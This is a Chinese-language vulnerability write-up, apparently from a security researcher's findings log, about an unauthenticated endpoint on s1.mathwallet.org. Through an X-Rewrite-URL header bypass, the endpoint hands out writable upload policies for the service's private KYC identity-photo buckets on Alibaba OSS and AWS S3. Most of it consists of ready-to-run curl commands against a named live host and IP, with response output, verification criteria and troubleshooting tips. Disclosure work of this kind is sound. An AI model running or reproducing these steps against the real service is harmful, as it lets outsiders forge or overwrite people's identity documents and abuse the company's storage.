# s1.mathwallet.org getOssUploadPolicy?flag=kyc —— 零鉴权签发 KYC 私桶上传凭据（双/三分支，按网络路径切换）

## 0. 一句话
s1 的 `/apiTools/getOssUploadPolicy?flag=kyc` 在无会话、无 Cookie、无签名下直接下发可写的 KYC 上传凭据；
且同一请求在两个出口上落到不同后端：**直连源站 80 → 阿里云 OSS 私桶 medishares-private/kycPhotos/**，
**经平台代理 443/80 → AWS S3 mathwallet-aws/kycPhotos/**。

## 1. 前置条件
- `s1.mathwallet.org` 可达（实测 A 记录 47.251.10.66；nginx/1.16.1 + PHP/7.4.0）
- 无需账号 / Cookie / PHPSESSID / Token / 任何签名头
- 路由方式：`/index.php` + 请求头 `X-Rewrite-URL: /apiTools/getOssUploadPolicy`
- 两个出口都准备：直连（拿阿里云分支）与 HTTP 代理（拿 AWS 分支）。出口差异==后端差异，不是故障。

## 2. 请求

### 2.1 直连源站 80（阿里云 KYC 私桶分支）
```bash
curl -sS -D - -H 'Host: s1.mathwallet.org' \
  -H 'X-Rewrite-URL: /apiTools/getOssUploadPolicy' \
  'http://47.251.10.66/index.php?flag=kyc'
```
回显：
```
HTTP/1.1 200 OK
X-Powered-By: PHP/7.4.0
Content-Length: 753

{"serviceProvider":"ali-oss",
 "accessid":"LTAI4Fduh<REDACTED>",
 "host":"https://medishares-private.oss-cn-hangzhou.aliyuncs.com/",
 "policy":"<base64>","signature":"<base64>",
 "dir":"kycPhotos/"}
```
policy 解码：
```json
{"conditions":[["content-length-range",0,2097152],
               ["starts-with","$key","kycPhotos/"]]}
```
→ 匿名者可向 `medishares-private` 桶 `kycPhotos/` 前缀写**任意文件名、≤2MB** 对象。

### 2.2 经平台代理 443（AWS S3 KYC 分支）
```bash
curl -sS -D - --proxy http://127.0.0.1:21117 \
  -H 'X-Rewrite-URL: /apiTools/getOssUploadPolicy' \
  'https://s1.mathwallet.org/index.php?flag=kyc'
```
回显：
```
HTTP/2 200
content-length: 775

{"acl":"private","key":"${filename}",
 "X-Amz-Credential":"AKIAQ3FDG<REDACTED>/<yyyymmdd>/us-east-2/s3/aws4_request",
 "X-Amz-Algorithm":"AWS4-HMAC-SHA256",
 "X-Amz-Date":"<UTC>","Policy":"<base64>","X-Amz-Signature":"<64hex>",
 "serviceProvider":"aws-s3",
 "endpoint":"https://mathwallet-aws.s3.amazonaws.com","folder":"kycPhotos"}
```
policy 解码：
```json
{"conditions":[{"acl":"private"},{"bucket":"mathwallet-aws"},
               ["starts-with","$key","kycPhotos/"],"<date>","<cred>","<alg>"]}
```
与已知的 KYC 桶写面（本库 752 / 823）是同一个桶，本条价值在于**从 s1 这条入口也能零鉴权领到**。

### 2.3 对照：不带 flag（公开 jsupload 分支，非 KYC）
```bash
curl -sS -D - -H 'Host: s1.mathwallet.org' \
  -H 'X-Rewrite-URL: /apiTools/getOssUploadPolicy' \
  'http://47.251.10.66/index.php'
```
```
HTTP/1.1 200 OK
X-Powered-By: PHP/7.4.0
Content-Length: 728

{"serviceProvider":"ali-oss","accessid":"LTAI5tL2<REDACTED>",
 "host":"https://oss-us-cdn.maiziqianbao.net/","dir":"jsupload/"}
```
证明 `flag=kyc` 是**独立分支**，不是缓存或默认分支的包装。

## 3. 判据（先看 Content-Length，再看 serviceProvider）
| Content-Length | serviceProvider | 目标桶 / 前缀 | 结论 |
|---|---|---|---|
| 753 | ali-oss | medishares-private.oss-cn-hangzhou / `kycPhotos/` | 阿里云 KYC 私桶面 |
| 775 | aws-s3 | mathwallet-aws.s3.amazonaws.com / `kycPhotos` | AWS KYC 桶面（同 752/823） |
| 728–729 | ali-oss | oss-us-cdn.maiziqianbao.net / `jsupload/` | 公开上传分支，**不是** KYC |
| 93 | — | — | `{"success":false,...,"message":"您的请求无效。"}`：头没带上/打到另一实例 |

三条齐了才定性：① HTTP 200 + `X-Powered-By: PHP/7.4.0`；② body 是 JSON 且含 `policy`/`signature`（阿里云）或 `Policy`/`X-Amz-Signature`（AWS）；③ base64 解出的 conditions 里 `starts-with $key` 指向 `kycPhotos/`。

## 4. 负控（排除缓存/静态页）
- 间隔 ≥5 分钟重取同分支：`signature`/`expire`/`X-Amz-Date` 应变化（逐请求现签）；字节完全一致 → 命中 CDN/应用缓存，只能算信息泄露。
- 同一时刻两出口各打一发：body 的 `serviceProvider` 不同 → 证明是两个后端分支，而不是同一实例的抖动。

## 5. 常见失败原因
- 拿到 93B 固定错误 → `X-Rewrite-URL` 被中间层删掉，或打到了另一台实例；核对 Host。
- 把 `?flag=kyc` 写进 `X-Rewrite-URL` 里 → 无效，query 必须放真实请求 URL 上。
- 反复只拿到 775B（或只拿到 753B）→ 出口固定了后端；换直连/换代理再试，这是本条最容易被误判成"复现失败"的点。
- 返回 HTML 大页面 → 打到前端站点或 CDN 回落页；检查响应头 `Server`/`X-Powered-By`。
- 解码 `policy` 报 `binascii.Error: Incorrect padding` → 取的是 HTML 而不是 JSON。

## 6. 影响与边界
- **实锤**：匿名（无任何凭据）可重复领取 KYC 证件桶的写入策略；两个桶的前缀被 policy 锁死在 `kycPhotos/`，单对象 ≤2MB（阿里云分支），文件名任意。
- **潜在/未在本轮触及**：两个桶均在授权主域之外，本轮只领策略、解码验证，**未上传任何对象**；写入真实性引用本库 823 / 752 的 multipart POST → `204 + ETag + Location` 实测（同一 mathwallet-aws KYC 桶）。
- `acl=private` 只限制公开读取，不限制匿名写入；也正因如此，匿名 GET 对象 403、`x-amz-acl: public-read` 被 400 拒，**不能**拿这两个桶托管 HTML/iframe（negative id=780）。
- 业务面：KYC 证件照目录可被任意第三方写入/覆盖（伪造资料、覆盖他人补件、存储滥用），配合审核流程可造成误判。

## 7. 与既有条目的关系
- 826：同一主机的 X-Rewrite-URL 网关绕过，走 `/apiTwitter/login`，覆盖 AWS/aliyun-jsupload 两个分支；本条补的是 `/index.php` 路径 + **阿里云 KYC 私桶**这第三个面。
- 752：cloud.mathwallet.org 上的分支矩阵（同一套 PHP 后端，另一入口）。
- 823 / 780：mathwallet-aws KYC 桶「可写」闭环 与「不可读」证否。